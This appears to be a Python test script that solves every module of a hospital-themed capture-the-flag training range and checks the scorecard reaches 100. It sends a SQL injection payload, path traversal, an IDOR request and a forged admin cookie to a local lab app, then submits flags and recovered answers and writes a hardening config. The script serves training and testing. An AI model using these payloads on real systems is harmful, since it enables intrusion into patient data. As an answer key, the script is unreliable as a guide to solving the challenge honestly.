#!/usr/bin/env python3
"""Full WorldSkills playthrough: solve every module and prove the scorecard hits 100.

    python3 hospital/ws_playthrough.py http://127.0.0.1:8070 /path/to/hospital-dir
"""
from __future__ import annotations

import json
import re
import sys
from pathlib import Path

import httpx

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8070").rstrip("/")
HDIR = Path(sys.argv[2]) if len(sys.argv) > 2 else None
FLAG = re.compile(r"CLX\{[0-9a-f]{16}\}")
c = httpx.Client(base_url=BASE, timeout=30)
n = 0


def ok(cond, msg):
    global n
    assert cond, f"FAIL {msg}"
    n += 1
    print("ok   ", msg)


def submit(task, answer):
    return c.post("/ws/submit", json={"task": task, "answer": answer}).json()


c.post("/ws/reset")

# ---------- Module A: Red Team (attack + submit flags) ----------
sqli = FLAG.search(c.get("/api/search", params={"q": "z' UNION SELECT 1,(SELECT value FROM config WHERE name='vault_secret'),3-- -"}).text).group(0)
idor = FLAG.search(json.dumps(c.get("/api/patients/1003").json(), ensure_ascii=False)).group(0)
trav = FLAG.search(c.get("/download", params={"file": "../private/flag.txt"}).text).group(0)
auth = FLAG.search(c.get("/admin", cookies={"role": "admin"}).text).group(0)
steg = FLAG.search(c.get("/static/scans/chest-xray.png").content.decode("latin-1")).group(0)
back = FLAG.search(c.get("/backup.sql").text).group(0)
for tid, fl in (("A1", sqli), ("A2", idor), ("A3", trav), ("A4", auth), ("A5", steg), ("A6", back)):
    ok(submit(tid, fl)["correct"], f"{tid}: флаг принят")

# ---------- Module C: Forensics (submit recovered facts) ----------
for tid, ans in (("C1", "HospitalPACS"), ("C2", "H0sp!talAdmin"), ("C3", "admin"), ("C4", "q")):
    ok(submit(tid, ans)["correct"], f"{tid}: ответ принят")

# ---------- Module D: incident report ----------
report = ("Найдены: SQL-инъекция в /api/search, IDOR в /api/patients, обход пути в /download, "
          "подделка admin-cookie, открытый бэкап backup.sql, флаг спрятан в снимке (стеганография). "
          "Меры: параметризованные запросы, проверка владельца, песочница путей, серверная авторизация.")
r = submit("D1", report)
ok(r["points"] == 10, f"D1: отчёт — {r['points']}/10 баллов")

# ---------- score BEFORE defending: Blue module must be 0 ----------
s = c.get("/ws/score").json()
blue = next(m for m in s["modules"] if m["id"] == "B")
ok(blue["points"] == 0, "до защиты модуль B = 0 баллов")
ok(s["total"] == 70, f"после A+C+D счёт 70/100 (сейчас {s['total']})")

# ---------- Module B: harden (edit hardening.json + remove steg file) ----------
if HDIR:
    (HDIR / "hardening.json").write_text(json.dumps({
        "sqli_parameterized": True, "patients_require_owner": True, "download_sandboxed": True,
        "admin_real_auth": True, "backup_removed": True}))
    try:
        (HDIR / "public" / "chest-xray.png").unlink()  # close the steg leak by removing the scan
    except FileNotFoundError:
        pass
    s = c.get("/ws/score").json()
    blue = next(m for m in s["modules"] if m["id"] == "B")
    ok(blue["points"] == 30, f"после защиты модуль B = 30 (сейчас {blue['points']})")
    ok(s["total"] == 100, f"итог 100/100 (сейчас {s['total']})")
else:
    print("skip  Blue module (pass hospital dir as arg 2)")

print(f"\nALL {n} PLAYTHROUGH CHECKS PASSED")
